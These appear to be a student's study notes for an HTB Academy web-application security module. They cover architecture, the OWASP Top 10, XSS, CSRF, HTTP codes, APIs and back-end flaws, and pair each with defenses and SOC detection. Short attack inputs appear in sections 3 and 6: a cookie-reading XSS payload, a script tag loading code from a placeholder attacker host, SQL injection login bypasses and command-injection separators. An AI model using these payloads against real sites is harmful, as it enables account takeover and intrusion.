# Introduction to Web Applications

- **Track:** HTB Academy — Junior Cybersecurity Analyst (CJCA)
- **Module:** Introduction to Web Applications (Completed)
- **Scope:** Web application architecture, Front-End vs. Back-End trust boundaries, client-side flaws (HTMLi, XSS, CSRF), Web Servers & HTTP status codes, Frameworks/APIs (SOAP vs. REST), common Back-End vulnerabilities, and vulnerability lifecycle terminology.

---

## 1. Web Application Layout & Architecture

### Evolution & Distribution
- **Static Websites (Web 1.0) vs. Web Apps (Web 2.0):** Static pages serve fixed HTML with minimal attack surface. Dynamic web apps process real-time user input through a Back-End and Database, expanding the attack surface across every form, parameter, and API.
- **Web Apps vs. Native OS Apps:** Web apps provide platform independence and **Version Unity** (single server-side update reaches all users), whereas native apps offer deeper OS/hardware integration and speed. Hybrid/PWA models bridge both.
- **Open-Source vs. Closed-Source:** Open-source apps (WordPress, Joomla, OpenCart) allow direct white-box source review and CVE/plugin matching; closed-source platforms (Wix, Shopify) require black-box behavioral testing.

### Infrastructure Models & Blast Radius
| Model | Layout | Security & Operational Impact |
| :--- | :--- | :--- |
| **Client–Server** | Front-End runs in browser; Back-End runs on remote server. | Core trust boundary: anything executed client-side can be inspected and modified. |
| **One Server** | Web server, apps, and DB on a single host. | Highest risk (*all eggs in one basket*). One RCE compromises all apps and data; single point of failure. |
| **Many Servers – One DB** | Web servers separated from a dedicated DB server. | Introduces asset segmentation, but requires strict DB least-privilege accounts to contain SQLi blast radius. |
| **Many Servers – Many DBs** | Load-balanced web servers + isolated DBs per app. | Strongest segmentation, access isolation, and redundancy. |

### Three-Tier Architecture & Modern Models
- **Presentation Layer:** Client-side UI (`HTML`, `CSS`, `JavaScript`) handling user interaction.
- **Application Layer:** Server-side business logic enforcing authentication, authorization, and data processing (note: OS execution bridges like IIS ISAPI or PHP-CGI carry historical RCE risk).
- **Data Layer:** Persistent storage (`SQL`/`NoSQL`) accessed strictly by the Application Layer, never directly by clients.
- **Microservices (SOA):** App decomposed into stateless, single-purpose services (e.g., Auth, Search, Payments) written in different languages. Expands **East–West** internal API attack surface.
- **Serverless:** Stateless functions run in ephemeral cloud containers; shifts risk from OS patching to IAM misconfigurations, code flaws, and third-party dependencies.
- **Architecture Security (Design Flaw vs. Coding Bug):** Clean code can still be fatally vulnerable if security controls like **RBAC (Role-Based Access Control)** were omitted in the architectural design.

---

## 2. Front-End vs. Back-End & OWASP Top 10

| Layer | Core Components | Default Testing Mode | Security Rule |
| :--- | :--- | :--- | :--- |
| **Front-End** | HTML (structure), CSS (design), JavaScript (logic) | **White-Box** (source visible in browser) | Never rely solely on client-side validation; attackers bypass it via DevTools or `curl`. |
| **Back-End** | Servers/Containers (Linux, Windows, Docker), Web Servers, Databases, Frameworks | **Black-Box** (becomes **White-Box** if open-source or source is leaked via **LFI**) | Sole authoritative trust boundary for input validation, auth, and authorization. |

### OWASP Top 10 (2021) Quick Map
| # | Category | Core Risk / SOC & Pentest Relevance |
| :---: | :--- | :--- |
| **1** | **Broken Access Control** | IDOR (`/user/701` -> `/user/702`), privilege escalation (`roleid=0`), accessing `/admin` as standard user. |
| **2** | **Cryptographic Failures** | Plaintext passwords, missing HTTPS, weak hashing/encryption, rolling custom crypto. |
| **3** | **Injection** | Untrusted input parsed as code/commands (SQLi, OS Command Injection, XSS). |
| **4** | **Insecure Design** | Missing architectural controls (no RBAC, no rate limiting on password reset). |
| **5** | **Security Misconfiguration** | Default creds, debug mode enabled, raw SQL errors exposed, misconfigured WAF. |
| **6** | **Vulnerable & Outdated Components** | Unpatched CMS, plugins, libraries, or web servers with public CVEs. |
| **7** | **Identification & Auth Failures** | Weak passwords, credential stuffing/spraying, predictable or uninvalidated session tokens. |
| **8** | **Software & Data Integrity Failures** | Unverified CDN scripts, insecure CI/CD pipelines, unsafe deserialization. |
| **9** | **Security Logging & Monitoring Failures** | **SOC priority:** missing logs/alerts for failed logins, `403`/`500` spikes, or admin changes. |
| **10** | **Server-Side Request Forgery (SSRF)** | Forcing the server to issue internal HTTP requests (`127.0.0.1`, cloud metadata `169.254.169.254`). |

> **Layer 8 Reminder:** Technical controls fail when human factors—misconfiguration, skipped patching, hardcoded debug backdoors, or social engineering—are ignored.

---

## 3. Front-End Vulnerabilities (HTMLi, XSS, CSRF)

### HTML Injection
Occurs when unsanitized input is rendered as active DOM markup instead of plain text (e.g., `prompt()` -> `.innerHTML`).
- **Impact:** Web defacement, malicious `<style>` manipulation, or injecting fake `<form>` phishing portals on a legitimate HTTPS domain.
- **Fix:** Use `.textContent` instead of `.innerHTML`, apply HTML entity encoding (`<` -> `&lt;`, `>` -> `&gt;`), and enforce CSP (`form-action`, `img-src`).

### Cross-Site Scripting (XSS)
Escalates HTML Injection to **JavaScript execution** in the victim's browser within the target site's origin.
- **Reflected XSS:** Payload in HTTP request is immediately reflected in the server's HTML response (requires phishing link).
- **Stored XSS:** Payload saved in Back-End DB (comments, profiles, tickets) and executes for every viewer (high-value target: Admins).
- **DOM XSS:** Client-side JS writes untrusted input directly into a DOM sink without the payload appearing in the server's HTML response.

```html
<!-- Payload breakdown: context breakout + error-triggered JS (bypasses HTML5 <script> block in .innerHTML) -->
#"><img src=/ onerror=alert(document.cookie)>
```

- **Defenses:** Context-aware output encoding, safe DOM sinks (`.textContent`), **`HttpOnly`** cookie flag (blocks `document.cookie` theft), and strict **`Content-Security-Policy` (CSP)**.
- **SOC Blind Spot:** Pure DOM XSS payloads placed after `#fragment` never reach the web server (`access.log` / WAF stay clean). Detect via **outbound web proxy & DNS egress logs** spotting anomalous exfiltration requests.

### Cross-Site Request Forgery (CSRF)
Forces an authenticated victim's browser to send unintended state-changing requests (password change, email update, admin creation) using automatically attached session cookies.
- **Trust Distinction (XSS vs. CSRF):**
  - **XSS** exploits the *user's trust in a website* (bidirectional: can send requests **and read responses**).
  - **CSRF** exploits the *website's trust in a user's browser* (blind/unidirectional: triggers state changes but cannot read responses under Same-Origin Policy; requires an active session).
- **XSS-Chained Action:** Loading external JS (`"><script src=//attacker.tld/exploit.js></script>`) inside a Stored XSS bypasses both Anti-CSRF tokens and `SameSite` because it runs same-origin.
- **Defenses:**
  1. **Validation** (enforce expected format) + **Sanitization** (strip dangerous characters) + **Output Encoding** on both Front-End and Back-End.
  2. **Anti-CSRF Synchronizer Token** (unique server-validated token stored per session/request).
  3. **`SameSite=Strict` or `Lax`** cookie attribute.
  4. **Re-authentication** (require current password/MFA before sensitive account changes).
  5. **WAF** as defense-in-depth only (never primary protection; can be bypassed).
- **SOC Detection:** Monitor sensitive `POST`/`PUT`/`DELETE` requests with external `Origin`/`Referer` headers or `Sec-Fetch-Site: cross-site`.

---

## 4. Web Servers & Confusable HTTP Status Codes

### Major Web Servers
- **Apache (`httpd`):** Open-source, modular (`mod_php`, CGI), per-directory `.htaccess` rules (frequent misconfiguration vector).
- **NGINX:** Open-source, async/event-driven architecture for high concurrency with low RAM/CPU; dominant as a **Reverse Proxy** / Load Balancer.
- **IIS:** Microsoft Windows Server + `.NET`; tight **Active Directory** integration (*Windows Auth* / NTLM / Kerberos).
- **Other common runtimes:** Apache Tomcat (Java), Node.js (JS Back-End).

### Easily Confused HTTP Status Codes
| Status Code(s) | Key Distinction | Pentest & SOC Signal |
| :--- | :--- | :--- |
| **`201 Created`** | Successful resource creation (standard `POST` REST API response). | Confirms write/insert succeeded. |
| **`301` vs. `302`** | `301` = Permanent redirect (cached); `302` = Temporary redirect (typical post-login flow). | Requires `curl -L` to follow `Location:` header. |
| **`401` vs. `403`** | **`401 Unauthorized`** = *Unauthenticated* (who are you?); **`403 Forbidden`** = *Unauthorized* (known identity, access denied). | `401` includes `WWW-Authenticate`; `403` during fuzzing proves a restricted resource exists. |
| **`400` vs. `405`** | `400` = Malformed syntax/JSON; `405` = Valid URL, disabled HTTP method. | `405` often exposes `Allow:` header listing permitted methods. |
| **`408` vs. `504`** | `408` = **Client** too slow sending request; `504` = **Upstream server** too slow replying to reverse proxy. | `408` floods hint at Slowloris DoS; `504` hints at DB locks or Time-Based Blind SQLi. |
| **`500` vs. `502`** | `500` = Application code crashed internally; `502` = Reverse proxy received invalid/dead response from upstream backend. | `500` spikes on `'`, `"`, or malformed inputs signal injection/parsing flaws. |

---

## 5. Development Frameworks & Web APIs

### Common Frameworks & Fingerprints
| Framework | Language | Common Fingerprints | Typical Security Pitfalls |
| :--- | :--- | :--- | :--- |
| **Laravel** | PHP | `laravel_session`, `XSRF-TOKEN` | Exposed `.env`, `APP_DEBUG=true` stack traces |
| **Express** | Node.js | `X-Powered-By: Express`, `connect.sid` | Minimalist defaults; security headers/CSRF must be added manually |
| **Django** | Python | `csrftoken`, `sessionid`, `/admin/` | Strong built-in ORM/CSRF protections; `DEBUG=True` leaks internals |
| **Rails** | Ruby | `_*_session`, `X-Runtime`, `X-Request-Id` | Mass assignment, unsafe deserialization in older versions |

### Query Parameters vs. SOAP vs. REST
- **Query Parameters:** Explicit `key=value` pairs in URL (`GET /search.php?item=apples`) or request body (`POST`).
- **SOAP (Simple Object Access Protocol):** Strict XML protocol wrapped in `<soap:Envelope>` (`Header`, `Body`, `Fault`). Supports stateful/complex serialized objects. Look for `?wsdl`; primary risks are **XXE (`<!DOCTYPE`/`<!ENTITY`)** and **Insecure Deserialization**.
- **REST (Representational State Transfer):** Stateless, resource-oriented architecture passing IDs via URL path (`/users/1`) and typically returning JSON. Uses standard HTTP methods (`GET`, `POST` [non-idempotent], `PUT` [idempotent], `DELETE`). Primary risks are **IDOR/BOLA** and **Mass Assignment**.

---

## 6. Common Back-End Vulnerabilities & Attack Chaining

| Vulnerability | Mechanism / Module Example | Impact | Defense & SOC Detection |
| :--- | :--- | :--- | :--- |
| **Broken Auth & Access Control** | Bypassing login (`' or 0=0 #` in *College Management System 1.2*) or accessing restricted routes/objects. | Account takeover, Admin panel access. | Strong session management, server-side RBAC & object ownership checks. Watch for sequential ID scraping and non-admin `200 OK` on `/admin`. |
| **Malicious File Upload** | Weak extension check bypassed via double extension (`shell.php.jpg` in *WP Responsive Thumbnail Slider 1.0*). | **RCE** via webshell. | Strict allowlist on final extension, magic-byte check/re-encode, UUID rename, disable script execution in `/uploads/`. Watch `POST` upload -> `GET /uploads/*.php`. |
| **Command Injection** | User input concatenated into OS shell call (`ip` + `\| COMMAND` in *WP Plainview Activity Monitor 20161228*; separators `;`, `\|`, `&&`, `\|\|`, `$(cmd)`). | Direct **RCE** on server OS. | Avoid OS shell calls; use native libraries or strict input allowlists. **SOC gold:** EDR/Sysmon process tree (`apache2`/`php-fpm` spawning `/bin/sh`, `id`, `nc`, `curl`). |
| **SQL Injection (SQLi)** | Unsanitized input concatenated into SQL (`"select * from users where name like '%$searchInput%'"`, bypassed via `' OR 1=1 -- `). | Auth bypass, full DB dump, file read/write, **RCE**. | **Prepared Statements (Parameterized Queries)** + DB least privilege. Watch WAF/logs for SQL syntax, `500` errors, DBMS banners, and response-size spikes. |

### Real-World Attack Chaining Pattern
`Web App SQLi` -> `Dump Active Directory email/username list` -> `Password Spraying against external VPN / OWA / M365` -> `Corporate Network Foothold`.
- **SOC Takeaway:** Never triage web anomalies in isolation—correlate WAF/`access.log` probing with downstream VPN, M365, and Active Directory failed-login telemetry.

---

## 7. Vulnerability Lifecycle & Core Terminology

| Term | Role in Lifecycle | Concrete Example |
| :--- | :--- | :--- |
| **CWE** | Weakness pattern / root-cause category | `CWE-89` (SQLi), `CWE-78` (Command Injection), `CWE-434` (File Upload) |
| **Vulnerability** | Flaw in code, design, or config | Upload filter allowing `shell.php.jpg` |
| **CVE** | Global ID for a specific product flaw (`CVE-YYYY-NNNNN`) | `CVE-2021-44228` (Log4Shell), `CVE-2017-0144` (EternalBlue) |
| **CVSS** | Severity score (`0.0`–`10.0`) based on Exploitability + CIA Impact | `9.8` / `10.0 Critical` |
| **Zero-Day / N-Day** | Exploited before patch exists (`0-day`) vs. after patch release (`N-day`) | Most real breaches exploit unpatched `N-day` servers |
| **PoC** | Minimal test proving the flaw exists without damage | `alert(1)` popup or `whoami` output |
| **Exploit** | Technique/script used to breach the vulnerability | Metasploit module automating upload bypass |
| **Payload** | Code executed *after* exploitation succeeds (swappable per exploit) | **Webshell**, **Reverse Shell** (outbound), **Bind Shell** (inbound) |
| **RCE / LPE** | Remote Code Execution on target / Local Privilege Escalation (`www-data` -> `root`) | Spawning `/bin/bash` via web flaw, then escalating to `root` |
| **Patch vs. Mitigation** | Permanent vendor fix vs. temporary workaround | Upgrading plugin vs. disabling PHP execution in `/uploads/` |

---

## 8. Lab & CLI Field Notes (Zsh / cURL)

- **Path vs. Query Parameter (`PATH_INFO` quirk):** Sending `/index.php/id=1` instead of `/index.php?id=1` on Apache+PHP returned `200 OK` with `Content-Length: 0` because Apache routed `/id=1` into `$_SERVER['PATH_INFO']`, leaving `$_GET['id']` empty.
- **Zsh `NOMATCH` Globbing:** Unquoted `?` is expanded by Zsh as a single-character filename wildcard (`zsh: no matches found`) before `curl` executes, and unquoted `&` backgrounds the command in both Zsh and Bash. Always single-quote URLs or use `-G -d`:
  ```bash
  curl -i 'http://<IP>:<PORT>/index.php?id=1'
  curl -i -G -d 'id=1' 'http://<IP>:<PORT>/index.php'
  ```
- **Trailing `%` Artifact (`PROMPT_EOL_MARK`):** When a server response omits a trailing newline (`\n`), Zsh prints a highlighted `%` before the next prompt (e.g., `superadmin%` with `Content-Length: 10`). Verify exact byte length via `Content-Length`—the `%` is shell formatting, not server output.